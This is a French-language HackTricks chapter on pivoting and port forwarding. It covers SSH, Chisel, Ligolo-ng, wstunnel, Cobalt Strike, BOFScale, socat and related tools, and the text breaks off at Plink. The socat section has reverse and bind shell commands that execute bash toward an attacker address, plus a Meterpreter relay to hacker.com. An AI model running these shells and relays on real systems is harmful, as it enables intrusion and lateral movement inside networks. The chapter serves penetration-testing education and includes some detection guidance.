# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Tunnellisation et redirection de ports

{{#include ../banners/hacktricks-training.md}}

Pour publier un service HTTP ou TCP local via un relais public, consultez [exposer des services locaux sur Internet](expose-local-to-the-internet.md). Ce chapitre traite de la redirection et du pivotement entre hôtes.

## <span class="translation-source-anchor" id="nmap-tip"></span>Conseil Nmap

> [!WARNING]
> La prise en charge des proxys par Nmap est limitée aux connexions TCP et n'a aucun effet sur les analyses de ping, de ports ou de détection du système d'exploitation. Lorsque le scanner se trouve derrière un proxy SOCKS, **désactivez la découverte des hôtes** (`-Pn`) et utilisez une **analyse TCP connect** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Hôte -> relais -> InternalA -> InternalB**

La commande finale utilise les options `-u` et `-i` d'Evil-WinRM pour indiquer le compte et l'hôte WinRM ; le port WinRM par défaut est 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH peut transférer des connexions X11, des ports TCP arbitraires et des sockets de domaine Unix via son canal chiffré.<sup>[[6]](#references)</sup>

Connexion graphique SSH (X)

`-Y` active le transfert X11 de confiance et `-C` demande la compression des données transférées.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Port2Port distant

Ouvrir un nouveau port sur le serveur SSH --> Autre port

La redirection distante (`-R`) écoute sur le serveur SSH et se connecte au côté local ; l'adresse de liaison explicite détermine les interfaces pouvant accéder à cette écoute.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Port local --> Hôte compromis (SSH) --> Third_box:Port

La redirection locale (`-L`) écoute sur le client et se connecte à la destination depuis le côté serveur SSH.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Port vers le réseau hôte (proxychains)

Port local --> Hôte compromis (SSH) --> N'importe où

La redirection dynamique (`-D`) crée un écouteur SOCKS4/SOCKS5 local dont les connexions sont ouvertes depuis le côté distant.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Multi-sauts avec ProxyJump

`-J`/`ProxyJump` se connecte à la cible via un ou plusieurs hôtes relais séparés par des virgules. Les options de redirection s'appliquent toujours à la connexion SSH finale ; l'écouteur SOCKS ci-dessous ouvre donc les connexions vers les destinations depuis `internal-target`, et non depuis le premier bastion. Cela évite de se connecter à un hôte bastion et d’y lancer un deuxième client SSH.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Les options propres aux hôtes bastions doivent être placées dans `~/.ssh/config` ; la configuration de la ligne de commande destinée à la destination n’est pas automatiquement appliquée aux hôtes intermédiaires.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Transfert de port inverse

Cette technique est utile pour obtenir des shells inversés depuis des hôtes internes, en passant par une DMZ jusqu’à votre hôte :

Le paramètre `GatewayPorts` du serveur détermine si une redirection distante peut écouter sur une adresse autre que l’interface de bouclage ; sa valeur par défaut est `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>Tunnel VPN

Cet exemple exécuté en tant que root crée des interfaces de tunnel sur les deux hôtes. Le serveur doit autoriser le transfert tun et le compte sélectionné doit avoir accès au périphérique tun ; `PermitRootLogin yes` est une façon d’utiliser le compte `root` ici.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Activer le transfert côté serveur

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Définir une nouvelle route côté client

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Sécurité – attaque Terrapin (CVE-2023-48795)**  
> OpenSSH 9.6 a ajouté une extension strict-KEX pour contrer l’attaque de Terrapin qui cible l’intégrité du transport lors de son établissement. Dans la mesure du possible, mettez à jour les deux pairs et suivez les recommandations des fournisseurs pour les anciennes implémentations, plutôt que de supposer que la seule version protège un canal redirigé.<sup>[[8]](#references)</sup>

## SSHUTTLE

Vous pouvez **tunnelliser** tout le **trafic** vers un **sous-réseau** via **ssh** , en passant par un hôte.\
Par exemple, rediriger tout le trafic destiné à 10.10.10.0/24

`sshuttle` fournit un proxy transparent via SSH et permet de sélectionner des sous-réseaux et une commande SSH personnalisée, comme illustré ci-dessous.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Se connecter avec une clé privée

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

La commande `portfwd` de Metasploit prend en charge les redirections locales et distantes, tandis que son module de proxy SOCKS est conçu pour fonctionner avec les routes de session ou `autoroute` et écoute par défaut sur le port 1080 dans ces exemples.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Port local --> Hôte compromis (session active) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Autre méthode :

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Le Beacon de Cobalt Strike peut relayer des connexions SOCKS4a/SOCKS5 via un Beacon ; `rportfwd` écoute sur l’hôte compromis, tandis que `rportfwd_local` établit la connexion à destination depuis le client Cobalt Strike.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>Proxy SOCKS

Ouvrez un port sur le Team Server, sur les interfaces qui doivent acheminer le trafic via le Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> Dans ce cas, le **port est ouvert sur l’hôte Beacon**, et non sur le Team Server, et le trafic est envoyé au Team Server, puis de là à l’hôte:port indiqué.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

Le manuel du transfert de port inversé précise le comportement suivant :<sup>[[14]](#references)</sup>

- Le transfert de port inversé de Beacon est conçu pour **tunnelliser le trafic vers le Team Server, et non pour le relayer entre machines individuelles**.
- Le trafic est **tunnellisé dans le trafic C2 de Beacon**, y compris via les liens P2P.
- Les ports élevés évitent généralement les restrictions liées aux ports privilégiés, mais les règles du système d’exploitation cible et les services à l’écoute existants s’appliquent toujours.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port en local

> [!WARNING]
> Dans ce cas, le **port est ouvert sur l’hôte Beacon**, et non sur le Team Server, et le **trafic est envoyé au client Cobalt Strike** (et non au Team Server), puis de là à l’hôte:port indiqué.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Overlay Yggdrasil en espace utilisateur avec yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) rejoint le maillage IPv6 chiffré de Yggdrasil sans interface TUN ni privilèges d’administrateur. Il fournit un écouteur SOCKS5 local pour les connexions vers l’overlay et le transfert TCP dans les deux sens.<sup>[[64]](#references)</sup> Un pivot doit pouvoir joindre un pair configuré, et le point de terminaison de l’opérateur doit également rejoindre le maillage pour accéder à son adresse overlay.<sup>[[65]](#references)</sup>

Générez une configuration et ajoutez l’URI d’un pair joignable dans sa section `Peers`, puis choisissez le mode d’écoute SOCKS ou d’exposition de port distant.<sup>[[64]](#references)[[65]](#references)</sup> Ce dernier expose un service lié à `127.0.0.1:8080` sur le port `18080` de l’adresse Yggdrasil du nœud, et non sur l’Internet ordinaire. Sur un maillage public, d’autres nœuds de l’overlay peuvent accéder au service exposé ; une connexion entre pairs ne constitue donc pas une limite de contrôle d’accès.<sup>[[64]](#references)[[66]](#references)</sup> Les commandes ci-dessous correspondent à des exécutions alternatives du même nœud.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Un agent Go peut intégrer la pile en espace utilisateur au lieu de lancer un processus `yggstack` distinct. ESET a documenté une implémentation qui générait une nouvelle identité Ed25519 à chaque démarrage, modifiant ainsi son adresse IPv6 overlay, et définissait `NodeInfo` comme vide ainsi que `NodeInfoPrivacy` pour limiter les métadonnées divulguées sur le nœud. Il communiquait avec un point de terminaison HTTPS au sein du maillage et pouvait exposer un écouteur TCP local via son adresse overlay.<sup>[[64]](#references)[[67]](#references)</sup>

L’overlay peut masquer la destination finale dans une vue ordinaire du trafic sortant, mais pas les connexions entre pairs ni l’adresse IP source visible par les pairs directs. Yggdrasil ne fournit pas l’anonymat.<sup>[[66]](#references)[[67]](#references)</sup> Consultez [la confidentialité réseau et la connectivité anonyme](../privacy/network-privacy-and-anonymous-connectivity.md) pour comprendre la distinction entre transport chiffré et anonymat.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat : transfert TCP en espace utilisateur sans compte

Tailcat utilise le plan de données WireGuard/NAT traversal/DERP de Tailscale, sans le plan de contrôle de Tailscale. Il ne nécessite ni compte Tailscale ni privilèges d’administrateur, et n’installe pas de routes sur l’hôte ni ne modifie le DNS. Contrairement à [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) ou au [tailnet BOFScale](#bofscale---cdn-fronted-in-process-tailnet) intégré au processus, le serveur partage une *adresse tailcat* par un canal distinct. Le client utilise cette adresse pour accéder à un port exposé par le nœud distant.<sup>[[62]](#references)</sup>

Pour un service TCP qui écoute déjà sur le port `4444` du nœud distant, lancez `serve` sur celui-ci et transmettez l’adresse affichée à `forward` sur le client. La deuxième commande se lie par défaut à `127.0.0.1:18080` ; un processus local qui ne prend en charge que les sockets TCP classiques peut donc se connecter à ce port de bouclage, tandis que Tailcat achemine son trafic vers le port distant `4444`.<sup>[[62]](#references)</sup> Les numéros de port ne sont pas spécifiques à Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

L’adresse contient la clé publique WireGuard du serveur et, par défaut dans les versions actuelles, une clé prépartagée. Considérez-la comme un identifiant d’accès : un serveur sans restriction accepte tout pair qui connaît l’adresse. Une adresse éphémère cesse de fonctionner à l’arrêt du serveur. Une clé `default` enregistrée permet à `serve` sans argument de réutiliser une adresse stable lors des exécutions suivantes ; vérifiez donc le message de démarrage et restreignez les clients avec `serve --allow` si l’adresse risque d’être exposée.<sup>[[62]](#references)</sup>

Les connexions peuvent emprunter une liaison UDP directe ou un relais DERP. Cela évite d’avoir besoin d’un domaine C2 dédié, mais ne fait pas disparaître l’activité réseau.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale – tailnet intégré au processus et masqué derrière un CDN

[BOFScale](https://github.com/NetSPI/BOFscale) exécute une surcouche Tailscale modifiée au sein d’un implant C2 Windows, sans installer de pilote TUN ni de service. Ses trois composants sont un BOF-PE `c-shared` asynchrone `tailscaled` en CGo, un petit BOF-PE C++ qui communique avec l’API locale et un pont TCP-vers-SOCKS5 asynchrone `socksportfwd`.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>TS2021 et DERP compatibles avec les CDN

Tailscale utilise normalement des mises à niveau HTTP propriétaires pour le canal de contrôle TS2021 fondé sur Noise et le relais DERP. BOFScale conserve ces flux d’octets, mais les transporte dans des WebSockets RFC 6455, en utilisant `Sec-WebSocket-Protocol: ts2021` ou `derp`, afin qu’une origine Headscale/DERP contrôlée par l’opérateur puisse se trouver derrière un CDN qui n’accepte que les mises à niveau WebSocket standard. Le client modifié réessaie TS2021 sur WebSockets après une réponse HTTP `500`, réessaie DERP après une réponse HTTP `426` et configure le composeur de connexions WebSocket DERP pour respecter la configuration du proxy de l’hôte ; le BOF définit `TS_DEBUG_DERP_WS_CLIENT=1` pour ignorer la première tentative, connue pour échouer.<sup>[[53]](#references)[[54]](#references)</sup>

Le CDN et le proxy d’origine doivent préserver les mises à niveau WebSocket pour `/ts2021` et `/derp`, transmettre `/key` comme une requête HTTP ordinaire et désactiver les délais d’expiration internes en lecture/écriture, car les sessions de relais peuvent rester ouvertes indéfiniment. La configuration Headscale fournie active `verify_clients`, ne publie que la carte DERP intégrée de l’opérateur et laisse `derp.urls` vide afin d’éviter un basculement vers les relais exploités par Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Démon intégré au processus et contrôle par canal nommé

Sauf indication contraire, le point d’entrée du BOF lance `tailscaled` avec `-tun=userspace-networking`, `-state mem:` et `-no-logs-no-support`, puis crée un canal nommé par UUID. Il redirige stdout/stderr de Go via un canal du système d’exploitation vers l’API de sortie de Beacon ; le démon complet et le runtime Go restent ainsi résidents, mais l’état et les journaux ne sont pas écrits dans un répertoire Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

Le client léger reproduit l’API locale HTTP/1.0 de Tailscale sur ce canal. Il ouvre le canal avec `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION`, car la couche `safesocket` du démon usurpe l’identité du client du canal, envoie `Tailscale-Cap: 125` et mappe l’API locale sur `up`, `down`, `status`, l’annonce de routes et les opérations d’arrêt.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Ne déchargez pas un BOF-PE Go mappé manuellement après avoir demandé au démon de s’arrêter : les goroutines du runtime et du ramasse-miettes peuvent continuer à s’exécuter dans une mémoire que le chargeur désalloue. Exécutez `tailscaled` dans un processus sacrifiable et terminez ce processus pour effectuer le nettoyage final.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Relayer le trafic provenant de l’hôte via SOCKS5 en espace utilisateur

Les connexions entrantes du tailnet et les routes de sous-réseau annoncées fonctionnent dans la pile réseau en espace utilisateur, mais les processus habituels de l’hôte compromis ne disposent d’aucune route système vers la superposition réseau. `socksportfwd` écoute donc sur un port TCP accessible depuis la victime, négocie SOCKS5 `NO AUTH` avec l’écouteur `0.0.0.0:1080` du démon, envoie une requête `CONNECT` vers une destination du tailnet et relaie les données dans les deux sens de manière asynchrone. Lorsque la cible est un nom MagicDNS, il utilise `ATYP_DOMAIN`, de sorte que `tailscaled` résout le nom sans l’exposer au résolveur Windows.<sup>[[53]](#references)[[54]](#references)</sup>

Un flux opérateur minimal est présenté ci-dessous ; le nœud opérateur et l’implant doivent tous deux utiliser les binaires modifiés, car Tailscale standard ne peut pas traverser cette architecture CDN.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Le transfert local permet de dissocier l’écouteur d’authentification apparent de l’outil de relais : contraindre une machine à s’authentifier auprès du port lié à l’hôte compromis, puis transférer la connexion via le tailnet vers `ntlmrelayx`, et la relayer ensuite vers AD CS, LDAP, HTTP, SMB ou une autre cible compatible. Voir [Contrainte NTLM via WebDAV](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) et [Relais ESC8 vers AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) pour les étapes spécifiques à la vulnérabilité ; BOFScale ne fournit que le transport.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Détection

Recherchez la combinaison plutôt qu’un seul indicateur faible : un runtime Go dans un processus qui n’est normalement pas basé sur Go, un canal UUID avec un SDDL permissif `D:(A;;GA;;;WD)`, un écouteur SOCKS `0.0.0.0:1080` inattendu et des WebSockets TLS de longue durée vers des adresses CDN. Avec l’inspection TLS, signalez `Sec-WebSocket-Protocol: derp` ou `ts2021` si le processus propriétaire n’est pas un service `tailscaled` autorisé. Les règles `bofscale.yar` du dépôt fournissent des signatures mémoire pour les trois composants BOF-PE.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Le projet fournit des points de terminaison de tunnel Web tels que `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` et `tunnel.php` ; téléversez un point de terminaison pris en charge avant de démarrer le proxy local.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Vous pouvez le télécharger depuis la page des versions de [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel transporte le trafic TCP/UDP via HTTP au moyen d’une connexion protégée par SSH ; utilisez des versions compatibles du client et du serveur, et vérifiez la syntaxe des commandes de la version choisie.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="socks-1"></span>chaussettes

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Transfert de ports

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) transporte les redirections statiques ou dynamiques via WebSocket, HTTP/2 ou WebTransport (HTTP/3 sur QUIC). Les versions actuelles prennent en charge TCP, UDP, les sockets Unix, stdio, SOCKS5, le proxy HTTP et les écouteurs de proxy transparent Linux en modes direct et inverse.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Pivot SOCKS5 inverse

Exécutez le serveur sur la machine de l’attaquant et faites établir la connexion sortante par le pivot avec `-R`. Dans cette direction, l’écouteur SOCKS5 est créé sur le **serveur** , tandis que les connexions demandées proviennent du réseau du **client/pivot** .<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Une redirection statique inverse utilise le même sens. Par exemple, la commande suivante expose `10.10.10.20:445`, tel qu’il est accessible depuis le pivot, sur le port de bouclage `8445` de la machine de l’attaquant :<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Détails de sortie réseau et de transport

- Ajoutez `-p http://user:pass@proxy:8080` au client pour franchir un proxy HTTP explicite. Utilisez `socks5h://127.0.0.1:1080` dans des clients tels que `curl` (ou activez le DNS via le proxy dans l’application) afin que les noms internes soient résolus au-delà du tunnel, plutôt que divulgués au résolveur local.<sup>[[52]](#references)</sup>
- `wss://` sélectionne WebSocket protégé par TLS. Un client `https://` sélectionne HTTP/2, mais la mise en tampon ou la conversion vers HTTP/1 par les proxys inverses/CDN perturbe fréquemment le flux bidirectionnel ; pour tester ce mode, exposez directement le serveur wstunnel.<sup>[[52]](#references)</sup>
- `wts://` sélectionne WebTransport sur QUIC. Démarrez le serveur avec `--enable-webtransport` (ou une URL d’écoute `wts://`) et autorisez UDP sur le port d’écoute. Ce mode ne peut pas traverser un proxy `CONNECT` HTTP conventionnel, car ce proxy transporte TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> Le projet amont avertit de ne pas considérer son certificat autosigné intégré comme une protection de la confidentialité. Préférez un certificat personnalisé valide ainsi que `--tls-verify-certificate` (ou mTLS), gardez les écouteurs de proxy sur l’interface de bouclage sauf si un accès distant est souhaité, et faites transiter les protocoles déjà sécurisés lorsque la confidentialité est importante.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Le guide de démarrage rapide de Ligolo-ng décrit une interface TUN sur le proxy, la validation de l’empreinte du certificat de l’agent et la configuration des routes vers le réseau tunnelisé.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Tunnelisation

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Liaison et écoute de l’agent

Ligolo-ng peut ajouter sur l’agent des écouteurs qui redirigent vers une adresse côté proxy, et sa plage réservée `240.0.0.0/4` peut être routée pour accéder aux services locaux de l’agent.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Accéder aux ports locaux de l’agent

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot établit le tunnel inverse depuis la machine victime et expose un proxy SOCKS4 sur l’adresse de bouclage de la machine de l’attaquant ; son fichier README décrit également les identifiants de proxy NTLM et les options de hachage.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Pivoter via un **proxy NTLM**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat combine des types d’adresses tels que `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` et `PROXY` ; les exemples ci-dessous combinent ces points de terminaison documentés.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Shell lié

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversé

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port via SOCKS

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter via Socat SSL

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Vous pouvez traverser un **proxy sans authentification** avec le type d’adresse `PROXY` documenté de socat, en exécutant cette ligne à la place de la précédente dans la console de la machine victime.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>Tunnel Socat SSL

**Console /bin/sh**

Créer des certificats des deux côtés : client et serveur

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Port2Port distant

Connecter le port SSH local (22) au port 443 de la machine de l’attaquant

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink est l’outil de connexion en ligne de commande de PuTTY, avec des options de transfert SSH similaires à celles de `ssh`.<sup>[[22]](#references)</sup>

